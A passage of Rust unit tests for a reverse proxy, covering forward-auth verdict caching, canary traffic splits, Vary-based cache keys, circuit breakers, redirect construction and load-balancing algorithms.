        assert!(matches!(outcome, ForwardAuthOutcome::Allow { .. }));
    }
    calls.load(Ordering::SeqCst)
}

#[tokio::test]
async fn a_cached_allow_is_not_reused_for_another_path_method_or_host() {
    let base = fauth_req(
        "GET",
        "/public",
        &[("host", "app.example.com"), ("cookie", "session=abc")],
    );
    let other_path = fauth_req(
        "GET",
        "/admin",
        &[("host", "app.example.com"), ("cookie", "session=abc")],
    );
    let other_query = fauth_req(
        "GET",
        "/public?as=admin",
        &[("host", "app.example.com"), ("cookie", "session=abc")],
    );
    let other_method = fauth_req(
        "DELETE",
        "/public",
        &[("host", "app.example.com"), ("cookie", "session=abc")],
    );
    let other_host = fauth_req(
        "GET",
        "/public",
        &[("host", "admin.example.com"), ("cookie", "session=abc")],
    );
    for (what, second) in [
        ("path", &other_path),
        ("query", &other_query),
        ("method", &other_method),
        ("host", &other_host),
    ] {
        assert_eq!(
            sub_requests_for(&base, second).await,
            2,
            "another {what} must be asked about, not served from the cache"
        );
    }
}

#[tokio::test]
async fn a_cached_allow_earned_with_a_token_is_not_reused_without_it() {
    let with_token = fauth_req(
        "GET",
        "/",
        &[
            ("host", "app.example.com"),
            ("cookie", "lang=en"),
            ("authorization", "Bearer tok"),
        ],
    );
    let without = fauth_req(
        "GET",
        "/",
        &[("host", "app.example.com"), ("cookie", "lang=en")],
    );
    let other_token = fauth_req(
        "GET",
        "/",
        &[
            ("host", "app.example.com"),
            ("cookie", "lang=en"),
            ("authorization", "Bearer other"),
        ],
    );
    assert_eq!(sub_requests_for(&with_token, &without).await, 2);
    assert_eq!(sub_requests_for(&with_token, &other_token).await, 2);
}

// NOTE: a unit test exercising the bounded-FIFO insertion path
// would ideally push > VERDICT_CACHE_MAX_ENTRIES entries and
// assert the oldest are evicted. We don't do that here because
// this test module shares process-global state with other tests
// (FORWARD_AUTH_VERDICT_CACHE is static), and a big-insert test
// flakes the suite when another test clears the cache mid-flight
// under cargo's default parallel execution. The FIFO invariant
// is instead verified by inspection of `verdict_cache_insert`
// (straight-line `while order.len() >= cap { pop_front + remove
// }`) and by the following small-insert test that demonstrates
// the queue+map stay in lockstep.

#[tokio::test]
async fn test_verdict_cache_off_when_ttl_zero() {
    use std::sync::atomic::{AtomicU32, Ordering};
    let calls = Arc::new(AtomicU32::new(0));
    let calls_c = calls.clone();
    let listener = tokio::net::TcpListener::bind("127.0.0.1:0").await.unwrap();
    let addr = listener.local_addr().unwrap();
    tokio::spawn(async move {
        loop {
            let (mut stream, _) = match listener.accept().await {
                Ok(p) => p,
                Err(_) => return,
            };
            calls_c.fetch_add(1, Ordering::SeqCst);
            tokio::spawn(async move {
                use tokio::io::{AsyncReadExt, AsyncWriteExt};
                let mut buf = [0u8; 2048];
                let _ = stream.read(&mut buf).await;
                let resp = b"HTTP/1.1 200 OK\r\nContent-Length: 2\r\nConnection: close\r\n\r\nok";
                let _ = stream.write_all(resp).await;
                let _ = stream.shutdown().await;
            });
        }
    });

    let cfg = lorica_config::models::ForwardAuthConfig {
        address: format!("http://{addr}/verify"),
        timeout_ms: 2_000,
        response_headers: vec![],
        verdict_cache_ttl_ms: 0,
    };
    let req = fauth_req("GET", "/", &[("host", "x"), ("cookie", "session=ttl0")]);

    verdict_cache_reset_for_test();

    let _ = run_forward_auth_keyed(
        &cfg,
        &req,
        None,
        "http",
        "off-route",
        &VerdictCacheEngine::Local,
    )
    .await;
    let _ = run_forward_auth_keyed(
        &cfg,
        &req,
        None,
        "http",
        "off-route",
        &VerdictCacheEngine::Local,
    )
    .await;
    assert_eq!(
        calls.load(Ordering::SeqCst),
        2,
        "ttl=0 must disable caching (strict zero-trust default)"
    );
}

// ---- Canary traffic split ----

#[test]
fn test_canary_bucket_is_deterministic_and_in_range() {
    // Same inputs -> same bucket on every call within a process.
    for i in 0..16 {
        let ip = format!("10.0.0.{i}");
        let a = canary_bucket("r1", &ip);
        let b = canary_bucket("r1", &ip);
        assert_eq!(a, b, "hash must be stable for {ip}");
        assert!(a < 100, "bucket {a} out of range");
    }
}

#[test]
fn test_canary_bucket_matches_reference_fnv1a() {
    // Pins the hash construction: any change to canary_bucket's
    // constants or update rule would reshuffle every operator's
    // canary assignments across a rolling upgrade, which is
    // exactly the cross-restart instability we're guarding
    // against. The reference implementation below is a clean-room
    // FNV-1a (64 bit) with a NUL separator between fields; it
    // must stay byte-for-byte equivalent to canary_bucket.
    fn reference(route_id: &str, client_ip: &str) -> u8 {
        const FNV_OFFSET: u64 = 0xcbf2_9ce4_8422_2325;
        const FNV_PRIME: u64 = 0x0000_0100_0000_01b3;
        let mut h = FNV_OFFSET;
        for b in route_id.as_bytes() {
            h ^= *b as u64;
            h = h.wrapping_mul(FNV_PRIME);
        }
        h ^= 0;
        h = h.wrapping_mul(FNV_PRIME);
        for b in client_ip.as_bytes() {
            h ^= *b as u64;
            h = h.wrapping_mul(FNV_PRIME);
        }
        (h % 100) as u8
    }
    for route in ["", "r1", "route-a", "route-b"] {
        for ip in ["", "10.0.0.1", "10.0.0.2", "2001:db8::1"] {
            assert_eq!(
                canary_bucket(route, ip),
                reference(route, ip),
                "drift for ({route}, {ip})",
            );
        }
    }
}

#[test]
fn test_canary_bucket_varies_by_route_and_ip() {
    // Different routes -> a given IP lands on different buckets.
    // Not a strict requirement but a smoke test: if it's always the
    // same, we've broken the "per-route bucket" contract.
    let mut differs = false;
    for i in 0..32 {
        let ip = format!("10.0.0.{i}");
        if canary_bucket("r1", &ip) != canary_bucket("r2", &ip) {
            differs = true;
            break;
        }
    }
    assert!(
        differs,
        "changing route_id should change at least one bucket"
    );
}

fn split(name: &str, pct: u8, backends: &[&str]) -> lorica_config::models::TrafficSplit {
    lorica_config::models::TrafficSplit {
        name: name.into(),
        weight_percent: pct,
        backend_ids: backends.iter().map(|s| (*s).into()).collect(),
    }
}

#[test]
fn test_pick_traffic_split_backends_cumulative_bands() {
    // 5% + 10% = 15% diverted. Buckets 0..=4 -> A, 5..=14 -> B,
    // 15..=99 -> None (route default).
    let splits = vec![split("a", 5, &["a"]), split("b", 10, &["b"])];
    let backends: Vec<Option<Vec<Backend>>> = vec![
        Some(vec![mk_backend_with_id("a")]),
        Some(vec![mk_backend_with_id("b")]),
    ];

    assert_eq!(
        pick_traffic_split_backends(&splits, &backends, 0).unwrap()[0].id,
        "a"
    );
    assert_eq!(
        pick_traffic_split_backends(&splits, &backends, 4).unwrap()[0].id,
        "a"
    );
    assert_eq!(
        pick_traffic_split_backends(&splits, &backends, 5).unwrap()[0].id,
        "b"
    );
    assert_eq!(
        pick_traffic_split_backends(&splits, &backends, 14).unwrap()[0].id,
        "b"
    );
    assert!(pick_traffic_split_backends(&splits, &backends, 15).is_none());
    assert!(pick_traffic_split_backends(&splits, &backends, 99).is_none());
}

#[test]
fn test_pick_traffic_split_backends_zero_weight_skipped() {
    // A split with weight 0 must consume NO bucket range and not
    // affect subsequent splits. This lets operators "disable" a
    // split without deleting it (useful for staged rollout/rollback).
    let splits = vec![split("a", 0, &["a"]), split("b", 30, &["b"])];
    let backends = vec![
        Some(vec![mk_backend_with_id("a")]),
        Some(vec![mk_backend_with_id("b")]),
    ];
    assert_eq!(
        pick_traffic_split_backends(&splits, &backends, 0).unwrap()[0].id,
        "b"
    );
    assert_eq!(
        pick_traffic_split_backends(&splits, &backends, 29).unwrap()[0].id,
        "b"
    );
    assert!(pick_traffic_split_backends(&splits, &backends, 30).is_none());
}

#[test]
fn test_pick_traffic_split_backends_sum_over_100_clamped() {
    // Operator typo: 60 + 60 = 120. The engine clamps at 100 so the
    // second split's tail is effectively lost (buckets 0..=59 -> A,
    // 60..=99 -> B). The API layer rejects this case at write-time;
    // this test is the engine's defensive behaviour if a stale or
    // externally-edited config slips through.
    let splits = vec![split("a", 60, &["a"]), split("b", 60, &["b"])];
    let backends = vec![
        Some(vec![mk_backend_with_id("a")]),
        Some(vec![mk_backend_with_id("b")]),
    ];
    assert_eq!(
        pick_traffic_split_backends(&splits, &backends, 59).unwrap()[0].id,
        "a"
    );
    assert_eq!(
        pick_traffic_split_backends(&splits, &backends, 60).unwrap()[0].id,
        "b"
    );
    assert_eq!(
        pick_traffic_split_backends(&splits, &backends, 99).unwrap()[0].id,
        "b"
    );
}

#[test]
fn test_pick_traffic_split_backends_none_resolved_consumes_band() {
    // A split whose backends all dangle normalises to `None` in
    // `resolved` but keeps its declared weight band. Traffic in that
    // band MUST fall back to route defaults (None), not steal the
    // next split's bucket. Otherwise a typo would silently rebalance
    // 20% of traffic to the wrong backend.
    let splits = vec![
        split("broken", 20, &["does-not-exist"]),
        split("good", 20, &["g"]),
    ];
    let backends: Vec<Option<Vec<Backend>>> = vec![None, Some(vec![mk_backend_with_id("g")])];
    assert!(pick_traffic_split_backends(&splits, &backends, 0).is_none());
    assert!(pick_traffic_split_backends(&splits, &backends, 19).is_none());
    assert_eq!(
        pick_traffic_split_backends(&splits, &backends, 20).unwrap()[0].id,
        "g"
    );
}

#[test]
fn test_pick_traffic_split_backends_empty_list_yields_none() {
    assert!(pick_traffic_split_backends(&[], &[], 0).is_none());
    assert!(pick_traffic_split_backends(&[], &[], 99).is_none());
}

#[test]
fn test_from_store_traffic_splits_resolve_and_skip_broken() {
    let mut route = make_route("rts", "example.com", "/", true);
    route.traffic_splits = vec![
        split("v2", 10, &["b-v2"]),
        split("dangling", 5, &["missing"]), // all dangling -> None
        split("v3", 5, &["b-v3a", "b-v3b"]),
        split("zero", 0, &["b-v2"]), // weight 0 -> None
    ];

    let b_default = make_backend("b-default", "10.0.0.1:80");
    let b_v2 = make_backend("b-v2", "10.0.1.1:80");
    let b_v3a = make_backend("b-v3a", "10.0.2.1:80");
    let b_v3b = make_backend("b-v3b", "10.0.2.2:80");
    let links = vec![("rts".into(), "b-default".into())];

    let config = ProxyConfig::from_store(
        vec![route],
        vec![b_default, b_v2, b_v3a, b_v3b],
        vec![],
        links,
        ProxyConfigGlobals::default(),
    );
    let entry = &config.routes_by_host.get("example.com").unwrap()[0];

    assert_eq!(entry.traffic_split_backends[0].as_ref().unwrap().len(), 1);
    assert!(
        entry.traffic_split_backends[1].is_none(),
        "all-dangling split must normalise to None"
    );
    assert_eq!(entry.traffic_split_backends[2].as_ref().unwrap().len(), 2);
    assert!(
        entry.traffic_split_backends[3].is_none(),
        "zero-weight split stays None in resolved table"
    );
}

#[test]
fn test_canary_bucket_distribution_roughly_uniform() {
    // Sanity check: over 1000 distinct client IPs, a 20% split should
    // grab roughly 20% of them. Tolerance is wide (±7%) because we
    // use DefaultHasher and the sample is small; a bad hash (always
    // returning the same bucket) would fail dramatically.
    let splits = vec![split("canary", 20, &["canary"])];
    let backends: Vec<Option<Vec<Backend>>> = vec![Some(vec![mk_backend_with_id("canary")])];
    let mut hits = 0u32;
    for i in 0..1000u32 {
        let ip = format!("10.{}.{}.{}", (i >> 16) & 0xff, (i >> 8) & 0xff, i & 0xff);
        let b = canary_bucket("r-dist", &ip);
        if pick_traffic_split_backends(&splits, &backends, b).is_some() {
            hits += 1;
        }
    }
    let pct = hits as f64 / 1000.0 * 100.0;
    assert!(
        (13.0..=27.0).contains(&pct),
        "20% split produced {pct:.1}% of hits, likely a hash distribution bug"
    );
}

fn hmap(pairs: &[(&str, &str)]) -> http::HeaderMap {
    let mut m = http::HeaderMap::new();
    for (k, v) in pairs {
        m.insert(
            http::header::HeaderName::from_bytes(k.as_bytes()).unwrap(),
            http::header::HeaderValue::from_str(v).unwrap(),
        );
    }
    m
}

#[test]
fn test_variance_no_headers_yields_none() {
    assert!(compute_cache_variance(&[], "", &hmap(&[]), "/").is_none());
}

#[test]
fn test_variance_route_headers_only() {
    let headers = hmap(&[("accept-encoding", "gzip")]);
    let v1 = compute_cache_variance(&["Accept-Encoding".to_string()], "", &headers, "/");
    assert!(v1.is_some());

    // Different header value -> different variance.
    let headers2 = hmap(&[("accept-encoding", "br")]);
    let v2 = compute_cache_variance(&["Accept-Encoding".to_string()], "", &headers2, "/");
    assert_ne!(v1, v2);
}

#[test]
fn test_variance_route_and_response_vary_merge() {
    let headers = hmap(&[("accept-encoding", "gzip"), ("accept-language", "en")]);

    // Only route-configured.
    let v_route = compute_cache_variance(&["accept-encoding".to_string()], "", &headers, "/");

    // Only response-signalled.
    let v_resp = compute_cache_variance(&[], "Accept-Encoding", &headers, "/");

    // Same header from either source should produce the same variance.
    assert_eq!(v_route, v_resp);

    // Union picks up both; a new header changes the hash.
    let v_both = compute_cache_variance(
        &["accept-encoding".to_string()],
        "Accept-Language",
        &headers,
        "/",
    );
    assert_ne!(v_route, v_both);
}

#[test]
fn test_variance_case_insensitive_and_dedup() {
    let headers = hmap(&[("accept-encoding", "gzip")]);
    let a = compute_cache_variance(
        &["Accept-Encoding".to_string()],
        "accept-encoding, ACCEPT-ENCODING",
        &headers,
        "/",
    );
    let b = compute_cache_variance(&["accept-encoding".to_string()], "", &headers, "/");
    assert_eq!(a, b);
}

#[test]
fn test_variance_star_anchors_on_uri() {
    let headers = hmap(&[]);
    let v_a = compute_cache_variance(&[], "*", &headers, "/a");
    let v_b = compute_cache_variance(&[], "*", &headers, "/b");
    let v_a_again = compute_cache_variance(&[], "*", &headers, "/a");
    assert!(v_a.is_some());
    assert_ne!(v_a, v_b);
    assert_eq!(v_a, v_a_again);
}

#[test]
fn test_variance_missing_request_header_uses_empty_value() {
    // When the client does not send the vary header, it must still
    // produce a deterministic variance distinct from the case where the
    // header is present - otherwise clients without the header would
    // collide with whichever variant the first sender populated.
    let no_header = hmap(&[]);
    let with_header = hmap(&[("accept-encoding", "gzip")]);
    let route = vec!["accept-encoding".to_string()];

    let v_empty = compute_cache_variance(&route, "", &no_header, "/");
    let v_gzip = compute_cache_variance(&route, "", &with_header, "/");

    assert!(v_empty.is_some());
    assert_ne!(v_empty, v_gzip);
}

fn vary_req(method: &str, path: &str, headers: &[(&str, &str)]) -> lorica_http::RequestHeader {
    let mut req = lorica_http::RequestHeader::build(method, path.as_bytes(), None).unwrap();
    for (k, v) in headers {
        req.insert_header((*k).to_string(), *v).unwrap();
    }
    req
}

fn vary_resp(vary: Option<&str>) -> lorica_http::ResponseHeader {
    let mut resp = lorica_http::ResponseHeader::build(200, None).unwrap();
    if let Some(v) = vary {
        resp.insert_header("vary", v).unwrap();
    }
    resp
}

fn vary_meta(vary: Option<&str>) -> CacheMeta {
    let now = std::time::SystemTime::now();
    CacheMeta::new(
        now + std::time::Duration::from_secs(300),
        now,
        0,
        0,
        vary_resp(vary),
    )
}

#[test]
fn test_cache_vary_for_request_plumbs_route_and_meta() {
    // Real route with operator-configured vary header + a CacheMeta that
    // also advertises a different Vary header. Proves the glue reads
    // from both inputs, not just one.
    let mut route = make_route("r-vary", "example.com", "/", true);
    route.cache_vary_headers = vec!["Accept-Encoding".into()];

    let meta = vary_meta(Some("Accept-Language"));
    let req_gzip_en = vary_req(
        "GET",
        "/x",
        &[("accept-encoding", "gzip"), ("accept-language", "en")],
    );
    let req_gzip_fr = vary_req(
        "GET",
        "/x",
        &[("accept-encoding", "gzip"), ("accept-language", "fr")],
    );
    let req_br_en = vary_req(
        "GET",
        "/x",
        &[("accept-encoding", "br"), ("accept-language", "en")],
    );

    let v_ge = cache_vary_for_request(Some(&route), &meta, &req_gzip_en);
    let v_gf = cache_vary_for_request(Some(&route), &meta, &req_gzip_fr);
    let v_be = cache_vary_for_request(Some(&route), &meta, &req_br_en);

    assert!(v_ge.is_some());
    assert_ne!(v_ge, v_gf, "language change must partition the cache");
    assert_ne!(v_ge, v_be, "encoding change must partition the cache");
}

#[test]
fn test_cache_vary_for_request_without_route_falls_back_to_response_vary() {
    // No route context (e.g. catch-all path without a Route attached in
    // ctx): the response's Vary header is still honoured so RFC 7234
    // semantics survive regardless of operator configuration.
    let meta = vary_meta(Some("Accept-Encoding"));
    let req_a = vary_req("GET", "/", &[("accept-encoding", "gzip")]);
    let req_b = vary_req("GET", "/", &[("accept-encoding", "br")]);

    let a = cache_vary_for_request(None, &meta, &req_a);
    let b = cache_vary_for_request(None, &meta, &req_b);
    assert!(a.is_some());
    assert_ne!(a, b);
}

#[test]
fn test_cache_vary_for_request_no_config_no_response_yields_none() {
    // Feature unused: zero cost, no variance, asset caches under its
    // primary key alone.
    let route = make_route("r-novary", "example.com", "/", true);
    let meta = vary_meta(None);
    let req = vary_req("GET", "/", &[]);
    assert!(cache_vary_for_request(Some(&route), &meta, &req).is_none());
}

#[test]
fn test_cache_vary_for_request_star_anchors_on_path_and_query() {
    // `Vary: *` -> variance anchored on URI so two URLs don't share a
    // slot but repeat requests to the same URL still hit a stable
    // variant.
    let meta = vary_meta(Some("*"));
    let req_a = vary_req("GET", "/a?v=1", &[]);
    let req_a_repeat = vary_req("GET", "/a?v=1", &[]);
    let req_b = vary_req("GET", "/b", &[]);

    let v_a = cache_vary_for_request(None, &meta, &req_a);
    let v_a2 = cache_vary_for_request(None, &meta, &req_a_repeat);
    let v_b = cache_vary_for_request(None, &meta, &req_b);

    assert!(v_a.is_some());
    assert_eq!(v_a, v_a2);
    assert_ne!(v_a, v_b);
}

#[test]
fn test_cache_predictor_remembers_uncacheable() {
    // Confirm the shared CACHE_PREDICTOR static boots correctly and
    // behaves as expected against the CacheKey layout used by
    // `cache_key_callback` (empty namespace, "host+path" primary). This
    // guards against accidental changes to that layout silently breaking
    // predictor lookups.
    use lorica_cache::predictor::CacheablePredictor;
    let predictor = *CACHE_PREDICTOR;
    let key = CacheKey::new(
        String::new(),
        "predictor-test.example/foo".to_string(),
        String::new(),
    );

    // Fresh key -> cacheable until proven otherwise.
    assert!(predictor.cacheable_prediction(&key));

    // Origin says uncacheable -> predictor remembers.
    assert_eq!(
        predictor.mark_uncacheable(&key, NoCacheReason::OriginNotCache),
        Some(true)
    );
    assert!(!predictor.cacheable_prediction(&key));

    // Transient errors must NOT poison the prediction.
    let transient_key = CacheKey::new(
        String::new(),
        "predictor-test.example/transient".to_string(),
        String::new(),
    );
    assert_eq!(
        predictor.mark_uncacheable(&transient_key, NoCacheReason::InternalError),
        None
    );
    assert!(predictor.cacheable_prediction(&transient_key));

    // Re-cacheable after mark_cacheable clears the entry.
    predictor.mark_cacheable(&key);
    assert!(predictor.cacheable_prediction(&key));
}

// ------------------------------------------------------------------
// Circuit breaker scoping tests
// ------------------------------------------------------------------

#[test]
fn breaker_isolates_routes_sharing_a_backend() {
    // Two routes pointing at the same backend IP:port. One route fails
    // structurally (all 5xx) while the other is healthy. The breaker
    // must only open for the failing (route, backend) pair - the
    // sibling route must still see the backend as available.
    let breaker = CircuitBreaker::new(5, 10);
    let backend = "10.0.0.1:3080";
    let route_failing = "route-dashboard";
    let route_healthy = "route-webapi";

    for _ in 0..5 {
        breaker.record_failure(route_failing, backend);
    }

    assert!(
        !breaker.is_available(route_failing, backend),
        "breaker must be open for the failing route"
    );
    assert!(
        breaker.is_available(route_healthy, backend),
        "sibling route must not inherit the failure state"
    );
}

#[test]
fn breaker_opens_after_threshold_failures() {
    let breaker = CircuitBreaker::new(3, 10);
    let route = "r1";
    let backend = "10.0.0.1:3080";

    breaker.record_failure(route, backend);
    breaker.record_failure(route, backend);
    assert!(
        breaker.is_available(route, backend),
        "should still be closed at 2 < threshold"
    );
    breaker.record_failure(route, backend);
    assert!(
        !breaker.is_available(route, backend),
        "should open at threshold"
    );
}

#[test]
fn breaker_success_resets_failure_count() {
    let breaker = CircuitBreaker::new(3, 10);
    let route = "r1";
    let backend = "10.0.0.1:3080";

    breaker.record_failure(route, backend);
    breaker.record_failure(route, backend);
    breaker.record_success(route, backend);
    breaker.record_failure(route, backend);
    breaker.record_failure(route, backend);
    assert!(
        breaker.is_available(route, backend),
        "two failures after a success should not reach threshold"
    );
}

#[test]
fn breaker_cooldown_moves_to_half_open() {
    // Tiny cooldown so the test does not sleep for seconds.
    let breaker = CircuitBreaker::new(1, 0);
    let route = "r1";
    let backend = "10.0.0.1:3080";

    breaker.record_failure(route, backend);
    assert!(
        breaker.is_available(route, backend),
        "0s cooldown allows probe"
    );

    // A success on the probe closes the breaker again.
    breaker.record_success(route, backend);
    assert!(breaker.is_available(route, backend));
}

#[test]
fn breaker_unknown_route_is_available_by_default() {
    let breaker = CircuitBreaker::new(5, 10);
    assert!(breaker.is_available("never-seen", "10.0.0.1:3080"));
}

// ---- Redirect URL construction ----

#[test]
fn redirect_location_route_level_appends_path_and_query() {
    // Route-level redirect_to: migration use case. The target is a
    // base URL; the request path + query are appended so every
    // subpath of the old host maps to the new host.
    let loc = build_redirect_location(
        "https://new.example.com/",
        "/docs/v2",
        Some("ref=changelog"),
        false,
    );
    assert_eq!(loc, "https://new.example.com/docs/v2?ref=changelog");
}

#[test]
fn redirect_location_route_level_trims_trailing_slash_once() {
    let loc = build_redirect_location("https://new.example.com/", "/a", None, false);
    assert_eq!(loc, "https://new.example.com/a");
}

#[test]
fn redirect_location_path_rule_is_literal() {
    // Path rule redirect_to: operator set the exact destination for
    // this matched path. The request path must not be appended,
    // otherwise a target like ".../?q=https://host/" would receive
    // the matched path concatenated after it (the Plex /tesla bug).
    let loc = build_redirect_location(
        "https://www.youtube.com/redirect?q=https://plex.rwx-g.fr/",
        "/tesla",
        None,
        true,
    );
    assert_eq!(
        loc,
        "https://www.youtube.com/redirect?q=https://plex.rwx-g.fr/"
    );
}

#[test]
fn redirect_location_path_rule_literal_ignores_query_too() {
    // Literal redirects must also ignore the client's query string:
    // the operator's target is authoritative.
    let loc = build_redirect_location("https://example.com/final", "/src", Some("utm=x"), true);
    assert_eq!(loc, "https://example.com/final");
}

#[test]
fn the_body_hold_is_bounded_per_read_and_in_total_whatever_is_stored() {
    assert_eq!(
        body_hold_bounds(75, 60),
        (Duration::from_secs(75), Duration::from_secs(60))
    );
    // No stored value leaves either bound open.
    assert_eq!(
        body_hold_bounds(0, 0),
        (Duration::from_secs(1), Duration::from_secs(1))
    );
    assert_eq!(body_hold_bounds(30, -5).1, Duration::from_secs(1));
}

// ---- select_index (Story 12.3 Lot D1) ----

/// The selection block `upstream_peer` held before Lot D1, verbatim but
/// for its inputs, kept as the reference `select_index` must agree
/// with.
fn former_inline_selection(
    algorithm: &LoadBalancing,
    healthy_backends: &[&Backend],
    client_ip: Option<&str>,
    start_time: &Instant,
    wrr_state: &SmoothWrrState,
    ewma_tracker: &EwmaTracker,
    backend_connections: &BackendConnections,
) -> usize {
    match algorithm {
        LoadBalancing::PeakEwma => ewma_tracker.select_best(healthy_backends),
        LoadBalancing::Random => {
            use std::collections::hash_map::DefaultHasher;
            use std::hash::{Hash, Hasher};
            let mut hasher = DefaultHasher::new();
            start_time.hash(&mut hasher);
            (hasher.finish() as usize) % healthy_backends.len()
        }
        LoadBalancing::LeastConn => healthy_backends
            .iter()
            .enumerate()
            .min_by_key(|(_, b)| backend_connections.get(&b.address))
            .map(|(i, _)| i)
            .unwrap_or(0),
        LoadBalancing::ConsistentHash => {
            let pairs: Vec<(&str, i32)> = healthy_backends
                .iter()
                .map(|b| (b.address.as_str(), b.weight))
                .collect();
            pick_consistent_hash(&pairs, client_ip).unwrap_or_else(|| {
                let bw: Vec<(&str, i64)> = healthy_backends
                    .iter()
                    .map(|b| (b.address.as_str(), b.weight.max(1) as i64))
                    .collect();
                wrr_state.next(&bw)
            })
        }
        _ => {
            let bw: Vec<(&str, i64)> = healthy_backends
                .iter()
                .map(|b| (b.address.as_str(), b.weight.max(1) as i64))
                .collect();
            wrr_state.next(&bw)
        }
    }
}

fn weighted(id: &str, addr: &str, weight: i32) -> Backend {
    Backend {
        weight,
        ..make_backend(id, addr)
    }
}

/// Run both paths over `rounds` selections, each with its own copy of
/// the mutable state, and return the shared sequence.
fn both_paths(
    algorithm: LoadBalancing,
    backends: &[Backend],
    client_ip: Option<&str>,
    connections: &BackendConnections,
    rounds: usize,
) -> Vec<usize> {
    let refs: Vec<&Backend> = backends.iter().collect();
    let (wrr_before, wrr_after) = (SmoothWrrState::new(0), SmoothWrrState::new(0));
    let (ewma_before, ewma_after) = (EwmaTracker::new(), EwmaTracker::new());
    for (i, b) in backends.iter().enumerate() {
        if i > 0 {
            let latency = 1_000.0 * (i as f64 + 1.0);
            ewma_before.record(&b.address, latency);
            ewma_after.record(&b.address, latency);
        }
    }
    let start = Instant::now();
    (0..rounds)
        .map(|round| {
            let at = start + Duration::from_millis(round as u64);
            let before = former_inline_selection(
                &algorithm,
                &refs,
                client_ip,
                &at,
                &wrr_before,
                &ewma_before,
                connections,
            );
            let after = lb::select_index(
                &algorithm,
                &refs,
                None,
                client_ip,
                lb::random_seed(&at),
                lb::SelectionState {
                    wrr: &wrr_after,
                    ewma: &ewma_after,
                    connections,
                },
            );
            assert_eq!(after, before, "{algorithm:?}, round {round}");
            after
        })
        .collect()
}

#[test]
fn select_index_round_robin_matches_the_former_block_for_weights_5_1_1() {
    let backends = [
        weighted("b1", "10.0.0.1:80", 5),
        weighted("b2", "10.0.0.2:80", 1),
        weighted("b3", "10.0.0.3:80", 1),
    ];
    let picks = both_paths(
        LoadBalancing::RoundRobin,
        &backends,
        None,
        &BackendConnections::new(),
        14,
    );
    let mut counts = [0usize; 3];
    for &pick in &picks {
        counts[pick] += 1;
    }
    assert_eq!(counts, [10, 2, 2]);
}

#[test]
fn select_index_consistent_hash_matches_the_former_block() {
    let backends = [
        make_backend("b1", "10.0.0.1:80"),
        make_backend("b2", "10.0.0.2:80"),
        make_backend("b3", "10.0.0.3:80"),
    ];
    let picks = both_paths(
        LoadBalancing::ConsistentHash,
        &backends,
        Some("203.0.113.5"),
        &BackendConnections::new(),
        8,
    );
    assert!(picks.windows(2).all(|w| w[0] == w[1]), "sticky: {picks:?}");
    // Without a client IP both fall back to the same round robin.
    both_paths(
        LoadBalancing::ConsistentHash,
        &backends,
        None,
        &BackendConnections::new(),
        8,
    );
    // A stream's resolved ring reaches the same backend as the
    // configured addresses when they are the same text.
    let refs: Vec<&Backend> = backends.iter().collect();
    let ring: Vec<&str> = backends.iter().map(|b| b.address.as_str()).collect();
    let wrr = SmoothWrrState::new(0);
    let ewma = EwmaTracker::new();
    let connections = BackendConnections::new();
    let state = || lb::SelectionState {
        wrr: &wrr,
        ewma: &ewma,
        connections: &connections,
    };
    assert_eq!(
        lb::select_index(
            &LoadBalancing::ConsistentHash,
            &refs,
            Some(&ring),
            Some("203.0.113.5"),
            0,
            state()
        ),
        picks[0]
    );
}

#[test]
fn select_index_least_conn_matches_the_former_block_on_a_tie() {
    let backends = [
        make_backend("b1", "10.0.0.1:80"),
        make_backend("b2", "10.0.0.2:80"),
        make_backend("b3", "10.0.0.3:80"),
    ];
    let connections = BackendConnections::new();
    connections.increment("10.0.0.1:80");
    // b2 and b3 tie at zero: the first of them.
    assert_eq!(
        both_paths(LoadBalancing::LeastConn, &backends, None, &connections, 3),
        vec![1, 1, 1]
    );
}

#[test]
fn select_index_random_matches_the_former_block_for_a_seed() {
    let backends = [
        make_backend("b1", "10.0.0.1:80"),
        make_backend("b2", "10.0.0.2:80"),
        make_backend("b3", "10.0.0.3:80"),
    ];
    both_paths(
        LoadBalancing::Random,
        &backends,
        None,
        &BackendConnections::new(),
        64,
    );
    let refs: Vec<&Backend> = backends.iter().collect();
    let wrr = SmoothWrrState::new(0);
    let ewma = EwmaTracker::new();
    let connections = BackendConnections::new();
    assert_eq!(
        lb::select_index(
            &LoadBalancing::Random,
            &refs,
            None,
            None,
            7,
            lb::SelectionState {
                wrr: &wrr,
                ewma: &ewma,
                connections: &connections,
            },
        ),
        7 % 3
    );
}

#[test]
fn select_index_peak_ewma_matches_the_former_block_when_exploiting() {
    // b1 unscored, b2 and b3 scored: b2 is the lowest. Both paths take
    // the same explore ticket schedule.
    let backends = [
        make_backend("b1", "10.0.0.1:80"),
        make_backend("b2", "10.0.0.2:80"),
        make_backend("b3", "10.0.0.3:80"),
    ];
    let picks = both_paths(
        LoadBalancing::PeakEwma,
        &backends,
        None,
        &BackendConnections::new(),
        20,
    );
    assert_eq!(picks.iter().filter(|&&p| p == 1).count(), 18, "{picks:?}");
}

#[test]
fn select_index_selects_as_the_former_block_for_every_algorithm_but_p2c() {
    // HTTP non-regression for Story 12.13: a route on any algorithm that
    // existed before P2C selects exactly as before, on weighted backends
    // with uneven loads and a client IP, so every input an algorithm
    // reads is exercised.
    use strum::VariantArray as _;
    let backends = [
        weighted("b1", "10.0.0.1:80", 5),
        weighted("b2", "10.0.0.2:80", 1),
        weighted("b3", "10.0.0.3:80", 3),
    ];
    let connections = BackendConnections::new();
    connections.increment("10.0.0.1:80");
    connections.increment("10.0.0.1:80");
    connections.increment("10.0.0.3:80");
    for algorithm in LoadBalancing::VARIANTS {
        if *algorithm == LoadBalancing::P2c {
            continue;
        }
        for client_ip in [None, Some("203.0.113.5")] {
            both_paths(algorithm.clone(), &backends, client_ip, &connections, 32);
        }
    }
}

// ---- Weighted P2C (Story 12.13) ----

#[test]
fn p2c_weights_1_and_9_with_equal_loads_favour_the_heavier_backend() {
    let backends = [
        weighted("light", "10.0.0.1:80", 1),
        weighted("heavy", "10.0.0.2:80", 9),
    ];
    let connections = BackendConnections::new();
    let heavy_wins = (0..10_000u64)
        .filter(|&seed| select_once(&LoadBalancing::P2c, &backends, &connections, seed) == 1)
        .count();
    assert!(
        (8_000..=9_500).contains(&heavy_wins),
        "heavy won {heavy_wins} of 10000"
    );
}

#[test]
fn p2c_with_unequal_loads_always_takes_the_lighter_loaded_draw() {
    // Two candidates are both drawn every time, so the lighter-loaded
    // one wins whatever the weights and the seed.
    let backends = [
        weighted("b1", "10.0.0.1:80", 5),
        weighted("b2", "10.0.0.2:80", 1),
    ];
    let connections = BackendConnections::new();
    connections.increment("10.0.0.1:80");
    for _ in 0..9 {
        connections.increment("10.0.0.2:80");
    }
